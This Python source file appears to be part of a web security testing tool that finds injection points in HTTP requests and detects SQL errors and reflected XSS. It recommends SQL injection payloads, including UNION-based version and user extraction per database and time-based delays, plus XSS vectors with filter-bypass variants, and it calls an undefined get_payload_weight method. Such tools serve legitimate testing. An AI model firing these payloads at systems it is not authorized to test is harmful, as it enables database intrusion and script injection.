# sectool_core/analyzer.py
import re
from urllib.parse import urlparse, parse_qs, unquote
from typing import Dict, List, Any, Optional


class RequestAnalyzer:
    def __init__(self):
        self.sql_patterns = {
            "error_based": [
                r"SQL syntax.*MySQL",
                r"Warning.*mysql_.*",
                r"MySQLSyntaxErrorException",
                r"valid MySQL result",
                r"PostgreSQL.*ERROR",
                r"pg_query\(\)",
                r"PostgreSQL.*syntax",
                r"ORA-[0-9]{5}",
                r"Oracle error",
                r"SQL Server.*Driver",
                r"Microsoft.*ODBC",
                r"Unclosed quotation mark"
            ],
            "boolean_based": [
                r"mysql_fetch_\w+\(\) expects parameter",
                r"supplied argument is not a valid MySQL",
                r"Invalid parameter count",
            ],
            "union_based": [
                r"The used SELECT statements have a different number of columns",
                r"Unknown column",
                r"Column count doesn't match"
            ]
        }

        self.xss_patterns = {
            "reflected": r"<script>|alert\(|onerror=|onload=|javascript:",
            "dom_based": r"document\.|window\.|location\.|eval\(",
            "dangerous_chars": [r"<", r">", r"\"", r"'", r"`", r";", r"\("],
            "dom_sinks": [r"innerHTML", r"document\.write", r"eval\(", r"setTimeout\(", r"location\.href"]
        }

        # Common test payloads for recommendations
        self.test_payloads = {
            "sql_error": ["'", "\"", "'\\", "\\", "')", "1'"],
            "sql_boolean": ["' AND '1'='1", "' AND '1'='2", "' OR '1'='1"],
            "sql_union": ["' UNION SELECT NULL--", "' UNION SELECT NULL,NULL--"],
            "sql_time": ["' AND SLEEP(5)--", "' WAITFOR DELAY '0:0:5'"],
            "xss_basic": ["<script>alert(1)</script>", "<img src=x onerror=alert(1)>"],
            "xss_event": ["<svg onload=alert(1)>", "<body onload=alert(1)>"],
            "xss_encoded": ["%3Cscript%3Ealert(1)%3C/script%3E", "javascript:alert(1)"]
        }

    def analyze(self, data: Dict) -> Dict:
        """Main analysis entry point"""
        request = data.get('request', {})
        response = data.get('response', {})

        analysis = {
            "injection_points": self.find_injection_points(request),
            "sql_analysis": self.analyze_sql(response),
            "xss_analysis": self.analyze_xss(request, response),
            "recommendations": [],
            "priority": "low",
            "session_id": data.get('session_id', None)
        }

        # Generate recommendations based on findings
        recommendations = []

        if analysis['sql_analysis']['vulnerable']:
            db_type = analysis['sql_analysis'].get('db_type', 'unknown')
            recommendations.extend(self.get_sqli_recommendations(db_type))
            analysis['priority'] = "high"

        if analysis['xss_analysis']['vulnerable']:
            context = analysis['xss_analysis'].get('context', 'html_body')
            recommendations.extend(self.get_xss_recommendations(context))
            if analysis['priority'] != "high":
                analysis['priority'] = "medium"

        # Add general recommendations if no specific vulns found
        if not recommendations:
            recommendations = self.get_general_recommendations(analysis['injection_points'])

        analysis['recommendations'] = recommendations[:15]  # Limit to 15

        return analysis

    def find_injection_points(self, request: Dict) -> List[Dict]:
        """Find all possible injection points in request"""
        points = []
        url = request.get('url', '')
        parsed = urlparse(url)

        # URL parameters
        if parsed.query:
            params = parse_qs(parsed.query, keep_blank_values=True)
            for param, values in params.items():
                value = values[0] if values else ""
                points.append({
                    "location": "url_param",
                    "name": param,
                    "value": value[:100] if value else "(empty)",
                    "type": self.classify_param(value)
                })

        # POST body
        body = request.get('body', '')
        if body:
            # Try to parse as URL encoded
            if '=' in body and ('&' in body or ';' in body):
                try:
                    params = parse_qs(body, keep_blank_values=True)
                    for param, values in params.items():
                        value = values[0] if values else ""
                        points.append({
                            "location": "post_param",
                            "name": param,
                            "value": value[:100] if value else "(empty)",
                            "type": self.classify_param(value)
                        })
                except:
                    pass
            # Try to parse as JSON
            elif body.strip().startswith('{') or body.strip().startswith('['):
                try:
                    import json
                    json_data = json.loads(body)
                    points.extend(self.extract_json_params(json_data))
                except:
                    pass

        # Headers
        headers = request.get('headers', {})
        interesting_headers = ['User-Agent', 'Referer', 'X-Forwarded-For', 'Cookie', 'X-Requested-With']
        for header in interesting_headers:
            if header in headers:
                points.append({
                    "location": "header",
                    "name": header,
                    "value": headers[header][:100],
                    "type": self.classify_param(headers[header])
                })

        # If no params found, add a note
        if not points:
            points.append({
                "location": "none",
                "name": "no_parameters",
                "value": "No injectable parameters detected",
                "type": "unknown"
            })

        return points

    def extract_json_params(self, json_obj: Any, prefix: str = "") -> List[Dict]:
        """Extract parameters from JSON structure"""
        points = []

        if isinstance(json_obj, dict):
            for key, value in json_obj.items():
                new_prefix = f"{prefix}.{key}" if prefix else key
                if isinstance(value, (dict, list)):
                    points.extend(self.extract_json_params(value, new_prefix))
                else:
                    points.append({
                        "location": "json_body",
                        "name": new_prefix,
                        "value": str(value)[:100],
                        "type": self.classify_param(str(value))
                    })
        elif isinstance(json_obj, list):
            for i, item in enumerate(json_obj):
                new_prefix = f"{prefix}[{i}]"
                points.extend(self.extract_json_params(item, new_prefix))

        return points

    def classify_param(self, value: str) -> str:
        """Classify parameter type based on value"""
        if not value or value == "(empty)":
            return "empty"
        elif re.match(r'^\d+$', value):
            return "numeric"
        elif re.match(r'^[a-zA-Z0-9_-]+$', value):
            return "alphanumeric"
        elif re.match(r'^[\w\.-]+@[\w\.-]+\.\w+$', value):
            return "email"
        elif re.match(r'^\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}$', value):
            return "ip_address"
        elif re.search(r'[<>"\']', value):
            return "contains_special"
        elif '%' in value or '\\x' in value:
            return "encoded"
        else:
            return "string"

    def analyze_sql(self, response: Dict) -> Dict:
        """Analyze response for SQL injection indicators"""
        body = response.get('body', '')
        status = response.get('status', 0)

        result = {
            "vulnerable": False,
            "db_type": None,
            "error_messages": [],
            "confidence": "low"
        }

        if not body:
            return result

        # Check for SQL errors
        for db_type, patterns in self.sql_patterns.items():
            for pattern in patterns:
                matches = re.findall(pattern, body, re.IGNORECASE)
                if matches:
                    result["vulnerable"] = True
                    result["db_type"] = self.detect_db_type(body)
                    result["error_messages"].extend(matches[:3])
                    result["confidence"] = "high"
                    break

        # Check for unusual response patterns (basic)
        if not result["vulnerable"]:
            # Look for common SQL keywords in errors
            sql_keywords = ['sql', 'query', 'database', 'mysql', 'postgres', 'oracle', 'odbc']
            body_lower = body.lower()

            for keyword in sql_keywords:
                if keyword in body_lower and ('error' in body_lower or 'exception' in body_lower):
                    result["vulnerable"] = True
                    result["confidence"] = "medium"
                    result["db_type"] = "unknown"
                    break

        return result

    def detect_db_type(self, body: str) -> str:
        """Detect database type from error messages"""
        body_lower = body.lower()

        if 'mysql' in body_lower or 'mariadb' in body_lower:
            return "MySQL/MariaDB"
        elif 'postgresql' in body_lower or 'pg_' in body_lower or 'pgsql' in body_lower:
            return "PostgreSQL"
        elif 'oracle' in body_lower or 'ora-' in body_lower:
            return "Oracle"
        elif 'microsoft' in body_lower or 'sql server' in body_lower or 'mssql' in body_lower:
            return "MSSQL"
        elif 'sqlite' in body_lower:
            return "SQLite"
        else:
            return "Unknown"

    def analyze_xss(self, request: Dict, response: Dict) -> Dict:
        """Analyze for XSS vulnerabilities"""
        request_body = str(request.get('body', '')) + str(request.get('url', ''))
        response_body = response.get('body', '')

        result = {
            "vulnerable": False,
            "reflections": [],
            "context": None
        }

        if not response_body:
            return result

        # Check for reflected payloads
        test_strings = ["<script>", "alert(", "onerror=", "javascript:", "onload=", "<img", "<svg"]

        # Simple reflection check - look for request values in response
        for test in test_strings:
            if test in request_body and test.lower() in response_body.lower():
                # Find the exact reflection
                response_lower = response_body.lower()
                pos = response_lower.find(test.lower())

                if pos >= 0:
                    result["vulnerable"] = True
                    result["reflections"].append({
                        "payload": test,
                        "position": pos,
                        "context": response_body[max(0, pos - 50):min(len(response_body), pos + 100)]
                    })

        # Determine reflection context if found
        if result["reflections"]:
            context = self.determine_xss_context(response_body, result["reflections"][0]["payload"])
            result["context"] = context

        return result

    # Add to analyzer.py - XSS severity scoring

    def calculate_xss_severity(self, working_payloads):
        """Calculate severity based on payload weights"""
        total_weight = 0
        techniques_found = []

        for payload in working_payloads:
            weight = self.get_payload_weight(payload)
            total_weight += weight
            techniques_found.append(payload.get('technique'))

        if total_weight >= 70:
            return "CRITICAL - Multiple advanced bypasses work"
        elif total_weight >= 50:
            return "HIGH - WAF bypass or expert vector works"
        elif total_weight >= 30:
            return "MEDIUM - Basic alerts work"
        elif total_weight >= 10:
            return "LOW - Only passive reflection detected"
        else:
            return "INFO - No XSS indicators"

    def determine_xss_context(self, body: str, payload: str) -> str:
        """Determine where payload is reflected"""
        payload_lower = payload.lower()
        body_lower = body.lower()
        pos = body_lower.find(payload_lower)

        if pos > 0:
            before = body_lower[max(0, pos - 30):pos]
            after = body_lower[pos + len(payload_lower):pos + len(payload_lower) + 30]

            if 'value="' in before or "value='" in before:
                return "html_attribute"
            elif '<script>' in before or '<script ' in before:
                return "javascript_block"
            elif 'href="' in before or "href='" in before:
                return "url_attribute"
            elif '<textarea' in before:
                return "textarea"
            elif '<input' in before:
                return "input_attribute"
            elif '<!--' in before:
                return "html_comment"
            else:
                return "html_body"

        return "unknown"

    def get_sqli_recommendations(self, db_type: str) -> List[str]:
        """Generate SQLi payload recommendations based on DB type"""
        recommendations = []

        # Error-based
        recommendations.append("Error-based: ' OR '1'='1")
        recommendations.append("Error-based: \" OR \"1\"=\"1")

        # Union-based
        recommendations.append("Union count: ' UNION SELECT NULL--")
        recommendations.append("Union count: ' UNION SELECT NULL,NULL--")
        recommendations.append("Union count: ' UNION SELECT NULL,NULL,NULL--")

        # DB-specific version extraction
        if db_type == "MySQL/MariaDB":
            recommendations.append("MySQL version: ' UNION SELECT @@version--")
            recommendations.append("MySQL database: ' UNION SELECT database()--")
            recommendations.append("MySQL user: ' UNION SELECT user()--")
        elif db_type == "PostgreSQL":
            recommendations.append("PostgreSQL version: ' UNION SELECT version()--")
            recommendations.append("PostgreSQL database: ' UNION SELECT current_database()--")
            recommendations.append("PostgreSQL user: ' UNION SELECT current_user--")
        elif db_type == "MSSQL":
            recommendations.append("MSSQL version: ' UNION SELECT @@version--")
            recommendations.append("MSSQL database: ' UNION SELECT DB_NAME()--")
            recommendations.append("MSSQL user: ' UNION SELECT SYSTEM_USER--")
        elif db_type == "Oracle":
            recommendations.append("Oracle version: ' UNION SELECT banner FROM v$version--")
            recommendations.append("Oracle database: ' UNION SELECT global_name FROM global_name--")
            recommendations.append("Oracle user: ' UNION SELECT user FROM dual--")

        # Time-based
        recommendations.append("Time-based (MySQL): ' AND SLEEP(5)--")
        recommendations.append("Time-based (MSSQL): ' WAITFOR DELAY '0:0:5'--")
        recommendations.append("Time-based (PostgreSQL): ' AND pg_sleep(5)--")

        # Boolean-based
        recommendations.append("Boolean test: ' AND '1'='1")
        recommendations.append("Boolean test: ' AND '1'='2")

        return recommendations

    def get_xss_recommendations(self, context: str) -> List[str]:
        """Generate XSS payload recommendations based on reflection context"""
        recommendations = []

        # Basic payloads
        recommendations.append("Basic: <script>alert(1)</script>")
        recommendations.append("Image: <img src=x onerror=alert(1)>")
        recommendations.append("SVG: <svg onload=alert(1)>")

        # Context-specific
        if context == "html_attribute":
            recommendations.append("Attribute break: \" onmouseover=alert(1) \"")
            recommendations.append("Attribute break: ' onfocus=alert(1) '")
            recommendations.append("Auto-focus: \" autofocus onfocus=alert(1) \"")
        elif context == "javascript_block":
            recommendations.append("String break: ';alert(1);//")
            recommendations.append("String break: \";alert(1);//")
            recommendations.append("Template literal: ${alert(1)}")
        elif context == "url_attribute":
            recommendations.append("javascript:alert(1)")
            recommendations.append("data:text/html,<script>alert(1)</script>")

        # Bypass techniques
        recommendations.append("Case variation: <ScRiPt>alert(1)</ScRiPt>")
        recommendations.append("Encoded: %3Cscript%3Ealert(1)%3C/script%3E")
        recommendations.append("Double encoded: %253Cscript%253Ealert(1)%253C/script%253E")
        recommendations.append("Event handler: <body onload=alert(1)>")
        recommendations.append("Iframe: <iframe srcdoc='<script>alert(1)</script>'>")

        return recommendations

    def get_general_recommendations(self, injection_points: List[Dict]) -> List[str]:
        """Generate general testing recommendations"""
        recommendations = []

        # Count injection points
        param_count = len([p for p in injection_points if p['location'] != 'none'])

        if param_count == 0:
            recommendations.append("No parameters found. Check for: JSON body, XML, multipart forms")
        else:
            recommendations.append(f"Found {param_count} injection points to test")
            recommendations.append("Start with: ' \" < > to test for input reflection")

        # Add basic test suggestions
        recommendations.append("Test SQL: ' OR '1'='1")
        recommendations.append("Test XSS: <script>alert(1)</script>")
        recommendations.append("Use Burp Repeater to modify requests manually")

        return recommendations